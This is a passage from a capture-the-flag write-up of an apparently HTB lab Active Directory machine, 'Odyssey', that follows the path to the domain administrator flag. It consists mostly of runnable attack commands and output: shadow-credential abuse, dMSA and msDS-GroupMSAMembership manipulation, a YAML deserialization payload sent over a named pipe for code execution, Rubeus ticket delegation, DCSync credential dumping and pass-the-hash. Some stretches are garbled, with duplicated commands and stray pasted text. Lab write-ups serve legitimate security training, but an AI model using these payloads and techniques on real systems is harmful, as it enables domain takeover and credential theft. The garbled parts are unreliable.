d-r---         4/28/2026   8:50 AM                Searches
d-r---         4/28/2026   8:50 AM                Videos


*Evil-WinRM* PS C:\Users\Administrator> cd Desktop
dir
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir


    Directory: C:\Users\Administrator\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        11/23/2026   8:59 PM             34 user.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> type user.txt
<REDACTED>

```


## Root Flag
The following are the steps I took to obtain the root flag.

```

➜  ~ evil-winrm -i 172.16.0.11 -u ptadmin -p 'Password123!'

<snip>
*Evil-WinRM* PS C:\Users\ptadmin\Desktop> upload ~/share/Windows/mimikatz.exe
*Evil-WinRM* PS C:\Users\ptadmin\Desktop> upload ~/share/Windows/PsExec.exe
<snip>

    Directory: C:\Users\ptadmin\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        11/24/2026   8:21 AM        1355264 mimikatz.exe
-a----        11/24/2026   8:07 AM         697136 PsExec.exe


*Evil-WinRM* PS C:\Users\ptadmin\Desktop>

```

I upload mimikatz.exe and PsExec.exe. Running `.\PsExec.exe -s -i powershell` will give me a powershell session as SYSTEM. I get the hash for ODYSSEY-DB and use that to query LDAP data. I have a helper script for this, but bloodhound/sharphound can do this as well.

I identify the following route through active directory from the current computer to DC.
```
AD candidate routes: ODYSSEY-DB$ -> DC01$ | engagement-wide
\nPath 1 (3 hops):
  1. ODYSSEY-DB$ -> svc-aegis-build via WriteProperty(msDS-KeyCredentialLink) | ACE variant #936559
     Incoming trustee: S-1-5-21-4175332977-3571604968-1809176562-6106
     Evidence run: b94657f496e3 | credential: e8a9a0e9e9b07e84
  2. svc-aegis-build -> svc-aegis-deploy via dMSA migration (combined ACL prerequisites)
     Combined permission evidence (candidate dMSA transition):
       - CreateChild(msDS-DelegatedManagedServiceAccount) on OU=Migrations,DC=odyssey,DC=htb | ACE #935154
       - WriteProperty(msDS-SupersededManagedAccountLink) on svc-aegis-deploy | ACE #936227
       - WriteProperty(msDS-SupersededServiceAccountState) on svc-aegis-deploy | ACE #936229
       - WriteProperty(msDS-ManagedAccountPrecededByLink) on svc-aegis-deploy | ACE #936228
  3. svc-aegis-deploy -> DC01$ [host/policy] via WinRMHostAccessPossible
     Host/policy capability (NOT acquisition of the computer AD identity)
       {'source': 'LDAP security token', 'sid': 'S-1-5-32-580'}
       {'source': 'effective GPO logon rights', 'allow_sids': ['S-1-1-0', 'S-1-5-11'], 'deny_sids': [], 'allow_policy': {'gpo': Exited WhoIsAD.
```

I execute the attack chain.

```
#Restoring key credentials
➜  Odyssey certipy shadow auto -u 'ODYSSEY-DB$@odyssey.htb' -hashes :71bc6be8565f0c9871070c3912b1680d \
  -account svc-aegis-build -dc-ip 172.16.0.10
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting user 'svc-aegis-build'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '7a0573b28cb74338a0ef518f02ab1bee'
[*] Adding Key Credential with device ID '7a0573b28cb74338a0ef518f02ab1bee' to the Key Credentials for 'svc-aegis-build'
[*] Successfully added Key Credential with device ID '7a0573b28cb74338a0ef518f02ab1bee' to the Key Credentials for 'svc-aegis-build'
[*] Authenticating as 'svc-aegis-build' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'svc-aegis-build@odyssey.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'svc-aegis-build.ccache'
File 'svc-aegis-build.ccache' already exists. Overwrite? (y/n - saying no will save with a unique filename): y
[*] Wrote credential cache to 'svc-aegis-build.ccache'
[*] Trying to retrieve NT hash for 'svc-aegis-build'
[*] Restoring the old Key Credentials for 'svc-aegis-build'
[*] Successfully restored the old Key Credentials for 'svc-aegis-build'
[*] NT hash for 'svc-aegis-build': bbc270509ec878cf516d5295fb4d774d
```
Confirmation:

```
➜  Odyssey bloodyAD --host 172.16.0.10 -d odyssey.htb -u svc-aegis-build -p :bbc270509ec878cf516d5295fb4d774d \
  get object 'svc-aegis-deploy' --attr distinguishedName,sAMAccountName

distinguishedName: CN=svc-aegis-deploy,OU=Migrations,DC=odyssey,DC=htb
sAMAccountName: svc-aegis-deploy
```
Granting genericAll and getting credentials.
```
➜  Odyssey bloodyAD --host 172.16.0.10 -d odyssey.htb -u svc-aegis-build -p :bbc270509ec878cf516d5295fb4d774d \
  add genericAll 'CN=dmsa-pipe-deploy,OU=Migrations,DC=odyssey,DC=htb' svc-aegis-build
[+] svc-aegis-build has now GenericAll on CN=dmsa-pipe-deploy,OU=Migrations,DC=odyssey,DC=htb
➜  Odyssey certipy shadow add -u svc-aegis-build -hashes :bbc270509ec878cf516d5295fb4d774d \
  -account 'dmsa-pipe-deploy$' -dc-ip 172.16.0.10
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting user 'dmsa-pipe-deploy$'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '24d4038be9854165afec998bf7b2a287'
[*] Adding Key Credential with device ID '24d4038be9854165afec998bf7b2a287' to the Key Credentials for 'dmsa-pipe-deploy$'
[*] Successfully added Key Credential with device ID '24d4038be9854165afec998bf7b2a287' to the Key Credentials for 'dmsa-pipe-deploy$'
[*] Saving certificate and private key to 'dmsa-pipe-deploy.pfx'
[*] Saved certificate and private key to 'dmsa-pipe-deploy.pfx'
```



```
➜  Odyssey bloodyAD --host 172.16.0.10 -d odyssey.htb -u svc-aegis-build -p :bbc270509ec878cf516d5295fb4d774d \
  set object 'dmsa-pipe-deploy$' msDS-GroupMSAMembership --raw --b64 -v 'AQAEgBQAAAAAAAAAAAAAACAAAAABAQAAAAAABRIAAAACAFAAAgAAAAAAJAD/A
Q8AAQUAAAAAAAUVAAAAcYbe+Ohd4tTy19Vr2UAAAAAAJAD/AQ8AAQUAAAAAAAUVAAAAcYbe+Ohd4tTy19Vr1RcAAA=='
[+] dmsa-pipe-deploy$'s msDS-GroupMSAMembership has been updated
➜  Odyssey writeup r 5
```

```
➜  Odyssey bloodyAD --host 172.16.0.10 -d odyssey.htb -u svc-aegis-build -p :bbc270509ec878cf516d5295fb4d774d \
  set object 'dmsa-pipe-deploy$' msDS-GroupMSAMembership \
  -v 'O:SYD:(A;;0xf01ff;;;S-1-5-21-4175332977-3571604968-1809176562-17101)(A;;0xf01ff;;;S-1-5-21-4175332977-3571604968-1809176562-6101
)'
[+] dmsa-pipe-deploy$'s msDS-GroupMSAMembership has been updated
➜  Odyssey writeup r 6
```

```
UserRealm    : odyssey.htb
StartTime    : 2026-11-24 21:18:59+00:00
EndTime      : 2026-11-25 07:18:52+00:00
RenewTill    : 2026-11-25 21:18:56+00:00
Flags        : renewable, enc-pa-rep, pre-authent, forwardable
Keytype      : 18
Key          : stNHhdGCHtJKZULmOgvNf6BY2kwC6qCz6G7q01VFO74=
EncodedKirbi :

    doIGBzCCBgOgAwIBBaEDAgEWooIE9TCCBPFhggTtMIIE6aADAgEFoQ0bC09EWVNTRVkuSFRCoiAwHqADAgECoRcwFRsGa3JidGd0
    GwtPRFlTU0VZLkhUQqOCBK8wggSroAMCARKhAwIBAqKCBJ0EggSZme4d9RtKYpOnERskkusa1KzXSFY0mRAe1zdV1Mh6AU/bbQCZ
    6KMjZmHb6Yptv6fqEwKSH9kH7xCtc9OMFZZajOeeLZosaL5C+947nn0fnVU7mdAE6ZD99+XfEcyBxpwlulMxiktxRyqkHY1CIygb
    6FdprdcjpE4aPV7W4CeTAsUXbOkeykQY6LhLagCjwjRpwuqxsMDjD8B3SuZONBmtD5ueYdBkRCyzX/GcN7xuM4WJZ7ov9indgxdU
    9r/lLH3WiAz65v9QpKQGDFavpdwmz1Cvo+qT6xQof7e3rLWWvJkdr9QSWCXfmCN2sQbXDLP0L1oARpcRWQiZ9SDIebJnBxegMalV
    f5/SU3+7OF85dc8hsbM09NhTmxLLly0/r7WZsn+5BcWBinosZEhqxRlguMjCiSOw4+eP5uAFwyjuPwZsjNs/cce9ayac3oWTZXPd
    5jTPUBL3WkQMmeUxqJkZQD2sE0o5lQbdPS6CDN3gBUgYJmByg+DGtJOnWI/Tjf+fWWMdK97yFLwaVAsv7UyFzP/PPtGpwgw4NP47
    v9BYkg/OqYfnLatKLCEuId7CpVbFUNS01tJNSXM3ozKkFR9598HfqU5TDoo9bGbTUsermmjbppmQzbncLcvtd6PHGddV3uq+zjYp
    IDa+xOsHIntGVz3KgkNzBifRiz3hcvpmb1ot8uAtaoL0mgJp5vrZq+7eeGevGVLE35gUECnw1ltUVJoQbJAYdIOHXVNJS+ZJDwQD
    ksFTI9V5MOxQIqb+RDLeVFQlsjwKJtUSh30at8tz/4KzUUzcf/B5Ou90AL+ATRnAJxEi3lRTmsTcb+z3KcsUDSvRM/gY6VFPF1+C
    P15XLMdPFTO8xP/6P0Z5BJmOyfA8E737MJ3JJLietxnSJozHvLqLxytljYRgkp4rtNzRjWeG4S9tjVaiQz4NLmy7cfjzyRGhbRRD
    Fom91z0w7Wk5RVD0Da7UOOlXLRxc9tJZu8SKvryHdpWlcE2jP0d20LzoNvtGpTaCoiR/eRDd+S/z6bLYtTo5LOEeUdyNO3X10wkg
    hHJMpSyv1nktMFxgXwXnr8ryD6RbhxPGM3eR415cM9fBPVa7HCrv7pHRTa54l5QuFxZPQRb82J4NyMgfxD3SMQcG7z45WAOvEwsD
    Q5sR4Sx38xmLkCNNS56MkLbci/ljuED84Iut1KyxY2mzJdkR7lFlY4okG+yp0wXeCzVY1pFVuM26N/QBnpdclHLCLsbOulYK/tSq
    YY38C01uqyzAlnQVszTBKAf8CrRzdfb3Ur6rNOZDcrbbRu7qrXWu46F3GEFiM0hOtJgWoVoxMMjqVZiyCvydvuSWN43vbWsHg4yF
    s/GHbUKKqsR8u2pVjpHpgzaglHhnmoHTCrfxTehMAy6LfxKGpzrXvbMkYZwGy+5xTayTxHDRFOkEVjPvgy3/n8BP+e4tXh7/lbrO
    b9VdtzZd11ukPo6pJi6V8+GXUlO4Ik5T8Vu9wSw8tLt8JtO/4IU7Enb9m0tVE69B0IpMrTVUxdDGPOyeaLoGLy71kyevC+ahy7lr
    fx1zqZ0ahvGZhIPq47VaEqOB/TCB+qADAgEAooHyBIHvfYHsMIHpoIHmMIHjMIHgoCswKaADAgESoSIEILLTR4XRgh7SSmVC5joL
    zX+gWNpMAuqgs+hu6tNVRTu+oQ0bC29keXNzZXkuaHRioh4wHKADAgEBoRUwExsRZG1zYS1waXBlLWRlcGxveSSjBQMDAEChpBEY
    DzIwMjYxMTI0MjExODUyWqURGA8yMDI2MTEyNDIxMTg1OVqmERgPMjAyNjExMjUwNzE4NTJapxEYDzIwMjYxMTI1MjExODU2WqgN
    GwtPRFlTU0VZLkhUQqkgMB6gAwIBAqEXMBUbBmtyYnRndBsLT0RZU1NFWS5IVEI=

dMSA current keys found in TGS:
AES256: 61161a3044c18ae54ff86954f944532c2e7f3adf053cf74a92bef3f1ca6864b5
AES128: 8ce07f886c93a51d8fe0ae12ee33f1cd
RC4: c96c5510e1faef2728f43442db9ccb85

dMSA previous keys found in TGS (including keys of preceding managed accounts):
RC4: 3a5026b2aa5ef2cbb7cb6a7be3a2bcfa
[+] Done!
```
And now I can log in to DC01 as svc-aegis-deply.

```

➜  ~ evil-winrm -i 172.16.0.10 -u svc-aegis-deploy -H 3a5026b2aa5ef2cbb7cb6a7be3a2bcfa

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\svc-aegis-deploy\Documents>

```
I begin enumerating DC01.

```
*Evil-WinRM* PS C:\Users\svc-aegis-deploy\Desktop> dir C:\ProgramData\AegisStream


    Directory: C:\ProgramData\AegisStream


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----          5/8/2026  12:55 PM                config
d-----          5/8/2026  12:54 PM                dpapi
d-----          5/8/2026  12:54 PM                keys
d-----          5/8/2026  12:51 PM                logs
d-----          5/8/2026  12:57 PM                telemetry

```
Keys is always an interesting folder, and I take a closer look.

```

*Evil-WinRM* PS C:\Users\svc-aegis-deploy\Desktop> dir C:\ProgramData\AegisStream\keys


    Directory: C:\ProgramData\AegisStream\keys


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----          5/8/2026  12:54 PM             32 auditor.key
-a----          5/8/2026  12:54 PM             32 operator.key
-a----          5/8/2026  12:54 PM             60 operator.key.enc
-a----          5/8/2026  12:54 PM             32 viewer.key



*Evil-WinRM* PS C:\Users\svc-aegis-deploy\Desktop> Format-Hex C:\ProgramData\AegisStream\keys\operator.key
Format-Hex C:\ProgramData\AegisStream\keys\viewer.key
Access to the path 'C:\ProgramData\AegisStream\keys\operator.key' is denied.
At line:1 char:1
+ Format-Hex C:\ProgramData\AegisStream\keys\operator.key
+ ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : ReadError: (C:\ProgramData\...ys\operator.key:String) [Format-Hex], UnauthorizedAccessException
    + FullyQualifiedErrorId : FormatHexFileAccessError,Format-Hex


           Path: C:\ProgramData\AegisStream\keys\viewer.key

           00 01 02 03 04 05 06 07 08 09 0A 0B 0C 0D 0E 0F

00000000   62 04 42 08 23 D7 20 23 C6 16 D1 4B C0 A5 DF A3  b.B.#× #Æ.ÑKÀ¥ß£
00000010   5F 54 97 88 B1 ED 8A 97 0B 92 CF 19 91 AC 8F A6  _T±í.Ï.¬¦
#This output was readable on my terminal screen. It distorted during coping to this writeup.
```

I find a usable key. Depending on system configuration, I may be able to leverage CVE-2022-1471 - SnakeYaml: Deserialization RCE. I push in this direction. I download the key and decrypt it.

```

*Evil-WinRM* PS C:\Users\svc-aegis-deploy\Desktop> $pipe = New-Object System.IO.Pipes.NamedPipeClientStream('.','AegisStreamMgmt','InOut','None','Identification')
$pipe.Connect(5000)
$pipe.Write($frame, 0, $frame.Length)
$pipe.Flush()

$buf = New-Object byte[] 8192
$read = $pipe.Read($buf, 0, $buf.Length)
$pipe.Dispose()

# skip magic(4) + reqid(4) + opcodelen(2) + opcode + payloadlen(4)
$ms = New-Object IO.MemoryStream(,$buf[0..($read-1)])
$br = New-Object IO.BinaryReader($ms)
$magic = $br.ReadBytes(4)
$reqId = $br.ReadInt32()
$opLen = $br.ReadInt16()
$opcode = [Text.Encoding]::UTF8.GetString($br.ReadBytes($opLen))
$payLen = $br.ReadInt32()
Write-Host "Opcode: $opcode"

$payload = $br.ReadBytes($payLen)
Write-Host "Payload length: $payLen"
Write-Host "Payload (UTF8):"
[Text.Encoding]::UTF8.GetString($payload)
Write-Host "`nPayload (hex):"
($payload | ForEach-Object { '{0:X2}' -f $_ }) -join ''
Opcode: OK
Payload length: 32
Payload (UTF8):
�t.�aQ�7����!��9������X

Payload (hex):
D5742ED26151833792FFD2D821959E0F1B85A1F922157639A6C7EC90C094D658
*

*Evil-WinRM* PS C:\Users\svc-aegis-deploy\Desktop> download operator.key.enc /home/kali/HTB/Odyssey/operator.key.enc

Info: Downloading C:\Users\svc-aegis-deploy\Desktop\operator.key.enc to /home/kali/HTB/Odyssey/operator.key.enc

Info: Download successful!
*Evil-WinRM* PS C:\Users\svc-aegis-deploy\Desktop>

```


```

➜  Odyssey python3 - << 'EOF'
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
kek = bytes.fromhex("D5742ED26151833792FFD2D821959E0F1B85A1F922157639A6C7EC90C094D658")
blob = open("operator.key.enc","rb").read()
nonce, tag, ct = blob[:12], blob[12:28], blob[28:]
plain = AESGCM(kek).decrypt(nonce, ct + tag, None)
print(plain.hex())
EOF
4b690afb33fd7f1bd2c4b36fce121b8b291352a5a0ed8632a0654422f401a83c
```


```
[Agent : root@odyssey-web] » listener_add --addr 0.0.0.0:4444 --to 10.10.16.167:4444
INFO[58017] Listener 0 created on remote agent!
[Agent : root@odyssey-web] »

```


```
*Evil-WinRM* PS C:\ProgramData\AegisStream>
*Evil-WinRM* PS C:\ProgramData\AegisStream> # Paths from the writeups
$viewerKey = [IO.File]::ReadAllBytes('C:\ProgramData\AegisStream\keys\viewer.key')
$wrapBlob  = [IO.File]::ReadAllBytes('C:\ProgramData\AegisStream\dpapi\operator.wrap.bin')

$opBytes = [Text.Encoding]::UTF8.GetBytes('DIAG_DECRYPT_TELEMETRY_BLOB')
$hmac = New-Object System.Security.Cryptography.HMACSHA256(,$viewerKey)
$sig = $hmac.ComputeHash($opBytes + $wrapBlob)

$ms = New-Object IO.MemoryStream
$bw = New-Object IO.BinaryWriter($ms)
$bw.Write([byte[]](0xAB,0x5E,0x91,0xA3))
$bw.Write([int32]1)
$bw.Write([int16]$opBytes.Length)
$bw.Write($opBytes)
$bw.Write([int32]$wrapBlob.Length)
$bw.Write($wrapBlob)
$bw.Write($sig)
$bw.Flush()
$frame = $ms.ToArray()

$pipe = New-Object System.IO.Pipes.NamedPipeClientStream('.', 'AegisStreamMgmt', 'InOut', 'None', 'Identification')
$pipe.Connect(10000)
$pipe.Write($frame, 0, $frame.Length)
$pipe.Flush()

# Read response (adjust buffer if needed)
$buf = New-Object byte[] 4096
$read = $pipe.Read($buf, 0, $buf.Length)
$pipe.Dispose()

# Parse the decrypted KEK out of the response and use it to decrypt operator.key.enc
# (AES-GCM). Paste the full response bytes or the extracted key if you get this far.
Write-Host "Response length: $read"
[BitConverter]::ToString($buf[0..($read-1)])
*Evil-WinRM* PS C:\ProgramData\AegisStream> # Paths from the writeups
$viewerKey = [IO.File]::ReadAllBytes('C:\ProgramData\AegisStream\keys\viewer.key')
$wrapBlob  = [IO.File]::ReadAllBytes('C:\ProgramData\AegisStream\dpapi\operator.wrap.bin')

$opBytes = [Text.Encoding]::UTF8.GetBytes('DIAG_DECRYPT_TELEMETRY_BLOB')
$hmac = New-Object System.Security.Cryptography.HMACSHA256(,$viewerKey)
$sig = $hmac.ComputeHash($opBytes + $wrapBlob)

$ms = New-Object IO.MemoryStream
$bw = New-Object IO.BinaryWriter($ms)
$bw.Write([byte[]](0xAB,0x5E,0x91,0xA3))
$bw.Write([int32]1)
$bw.Write([int16]$opBytes.Length)
$bw.Write($opBytes)
$bw.Write([int32]$wrapBlob.Length)
$bw.Write($wrapBlob)
$bw.Write($sig)
$bw.Flush()
$frame = $ms.ToArray()

$pipe = New-Object System.IO.Pipes.NamedPipeClientStream('.', 'AegisStreamMgmt', 'InOut', 'None', 'Identification')
$pipe.Connect(10000)
$pipe.Write($frame, 0, $frame.Length)
$pipe.Flush()

# Read response (adjust buffer if needed)
$buf = New-Object byte[] 4096
$read = $pipe.Read($buf, 0, $buf.Length)
$pipe.Dispose()

# Parse the decrypted KEK out of the response and use it to decrypt operator.key.enc
# (AES-GCM). Paste the full response bytes or the extracted key if you get this far.
Write-Host "Response length: $read"
[BitConverter]::ToString($buf[0..($read-1)])
Response length: 80
AB-5E-91-A3-01-00-00-00-02-00-4F-4B-20-00-00-00-D5-74-2E-D2-61-51-83-37-92-FF-D2-D8-21-95-9E-0F-1B-85-A1-F9-22-15-76-39-A6-C7-EC-90-C0-94-D6-58-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00
*Evil-WinRM* PS C:\ProgramData\AegisStream>

```

4b690afb33fd7f1bd2c4b36fce121b8b291352a5a0ed8632a0654422f401a83c



```
*Evil-WinRM* PS C:\ProgramData\AegisStream>
*Evil-WinRM* PS C:\ProgramData\AegisStream> $opKey = [byte[]](0x4b,0x69,0x0a,0xfb,0x33,0xfd,0x7f,0x1b,0xd2,0xc4,0xb3,0x6f,0xce,0x12,0x1b,0x8b,0x29,0x13,0x52,0xa5,0xa0,0xed,0x86,0x32,0xa0,0x65,0x44,0x22,0xf4,0x01,0xa8,0x3c)

$nl = [char]10
$yaml = "--- !System.Windows.Data.ObjectDataProvider%2CPresentationFramework" + $nl +
        "ObjectInstance:" + $nl +
        "  !System.Diagnostics.Process%2CSystem.Diagnostics.Process" + $nl +
        "  StartInfo:" + $nl +
        "    !System.Diagnostics.ProcessStartInfo%2CSystem.Diagnostics.Process" + $nl +
        "    FileName: cmd.exe" + $nl +
        "    Arguments: '/c whoami > C:\ProgramData\AegisStream\logs\rce.txt'" + $nl +
        "MethodName: Start"

$opcode  = [Text.Encoding]::UTF8.GetBytes('CONFIG_IMPORT')
$payload = [Text.Encoding]::UTF8.GetBytes($yaml)

$toSign = New-Object byte[] ($opcode.Length + $payload.Length)
[Array]::Copy($opcode, 0, $toSign, 0, $opcode.Length)
[Array]::Copy($payload, 0, $toSign, $opcode.Length, $payload.Length)

$hmac = New-Object System.Security.Cryptography.HMACSHA256(,$opKey)
$sig  = $hmac.ComputeHash($toSign)

$reqId  = [BitConverter]::GetBytes([uint32]1)
$opLen  = [BitConverter]::GetBytes([uint16]$opcode.Length)
$payLen = [BitConverter]::GetBytes([uint32]$payload.Length)

$frame = [byte[]](0xAB,0x5E,0x91,0xA3) + $reqId + $opLen + $opcode + $payLen + $payload + $sig

$pipe = New-Object System.IO.Pipes.NamedPipeClientStream(
    '.', 'AegisStreamMgmt',
    [System.IO.Pipes.PipeDirection]::InOut,
    [System.IO.Pipes.PipeOptions]::None,
    [System.Security.Principal.TokenImpersonationLevel]::Identification)

$pipe.Connect(5000)
$pipe.Write($frame, 0, $frame.Length)
$pipe.Flush()

# Read reply (optional but useful)
$buf = New-Object byte[] 64
$n = $pipe.Read($buf, 0, $buf.Length)
$pipe.Close()

Start-Sleep 1
Get-Content C:\ProgramData\AegisStream\logs\rce.txt
odyssey\svc-aegis-stream
*Evil-WinRM* PS C:\ProgramData\AegisStream>

```
I have RCE as the service account. That account has DCSync rights. I upload Rubeus and try to run it.
```
*Evil-WinRM* PS C:\Users\svc-aegis-deploy\Documents> cmd /c "icacls C:\Users\svc-aegis-deploy\Documents\Rubeus.exe /grant Everone:RX"
cmd.exe : Everone: No mapping between account names and security IDs was done.
    + CategoryInfo          : NotSpecified: (Everone: No map...y IDs was done.:String) [], RemoteException
    + FullyQualifiedErrorId : NativeCommandError
Successfully processed 0 files; Failed processing 1 files
*Evil-WinRM* PS C:\Users\svc-aegis-deploy\Documents> cmd /c "icacls C:\Users\svc-aegis-deploy\Documents\Rubeus.exe /grant Everyone:RX"
processed file: C:\Users\svc-aegis-deploy\Documents\Rubeus.exe
Successfully processed 1 files; Failed processing 0 files
*Evil-WinRM* PS C:\Users\svc-aegis-deploy\Documents> cmd /c "icacls C:\Users\svc-aegis-deploy\Documents /grant Everyone:RX"
processed file: C:\Users\svc-aegis-deploy\Documents
Successfully processed 1 files; Failed processing 0 files
*Evil-WinRM* PS C:\Users\svc-aegis-deploy\Documents> cmd /c "icacls C:\Users\svc-aegis-deploy /grant Everyone:RX"
processed file: C:\Users\svc-aegis-deploy
Successfully processed 1 files; Failed processing 0 files
*Evil-WinRM* PS C:\Users\svc-aegis-deploy\Documents>With the ACLs fixed I use another CONFIG_IMPORT frame to run Rubeus.exe tgtdeleg /nowrap as svc-aegis-stream. The output contains a base64 TGT. I extract the ticket, convert it, and DCSync:Bash➜  Odyssey echo 'doIGDDCCBgigAwIBBaEDAgEWooI<snip>ADAgECoRcwFRsGa3JidGd0GwtPRFlTU0VZLkhUQg==' | base64 -d > svc-aegis-stream.kirbi
```
With the ACLs fixed I use another CONFIG_IMPORT frame to run Rubeus.exe tgtdeleg /nowrap as svc-aegis-stream.
```
*Evil-WinRM* PS C:\Users\svc-aegis-deploy\Documents> $nl = [char]10
$yaml = "--- !System.Windows.Data.ObjectDataProvider%2CPresentationFramework" + $nl +
        "ObjectInstance:" + $nl +
        "  !System.Diagnostics.Process%2CSystem.Diagnostics.Process" + $nl +
        "  StartInfo:" + $nl +
        "    !System.Diagnostics.ProcessStartInfo%2CSystem.Diagnostics.Process" + $nl +
        "    FileName: cmd.exe" + $nl +
        "    Arguments: '/c C:\ProgramData\AegisStream\Rubeus.exe tgtdeleg /nowrap > C:\ProgramData\AegisStream\logs\rubeus_out.txt 2>&1'" + $nl +
        "MethodName: Start"
*Evil-WinRM* PS C:\Users\svc-aegis-deploy\Documents> type C:\ProgramData\AegisStream\logs\rubeus_out.txt
   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.3.3

[*] Action: Request Fake Delegation TGT (current user)
[*] No target SPN specified, attempting to build 'cifs/dc.domain.com'
[*] Initializing Kerberos GSS-API w/ fake delegation for target 'cifs/DC01.odyssey.htb'
[+] Kerberos GSS-API initialization success!
[+] Delegation requset success! AP-REQ delegation ticket is now in GSS-API output.
[*] Found the AP-REQ delegation ticket in the GSS-API output.
[*] Authenticator etype: aes256_cts_hmac_sha1
[*] Extracted the service ticket session key from the ticket cache:
cYO4jAC+t1PsGDOSfVIblC+SQgjGEIHZgmLeVlOgaCI=
[+] Successfully decrypted the authenticator
[*] base64(ticket.kirbi):
doIGDDCCBgigAwIBBaEDAgEWooI<snip>ADAgECoRcwFRsGa3JidGd0GwtPRFlTU0VZLkhUQg==
*Evil-WinRM* PS C:\Users\svc-aegis-deploy\Documents>I extract the ticket, convert it, and DCSync:
```
And on my attack box:

```
➜  Odyssey impacket-ticketConverter svc-aegis-stream.kirbi svc-aegis-stream.ccache
[*] converting kirbi to ccache...
[+] done
➜  Odyssey KRB5CCNAME=svc-aegis-stream.ccache impacket-secretsdump -k -no-pass \
  -dc-ip 172.16.0.10 'odyssey.htb/svc-aegis-stream@dc01.odyssey.htb' -just-dc-user Administrator
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:890b9e96245f6895e06adfe92ad1e81f:::
[*] Cleaning up... 
```

With the Administrator hash, I can PtH with evil-winrm
```
➜  Odyssey Bash➜  ~ evil-winrm -i 172.16.0.10 -u Administrator -H 890b9e96245f6895e06adfe92ad1e81f

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents> type C:\Users\Administrator\Desktop\root.txt
<REDACTED>
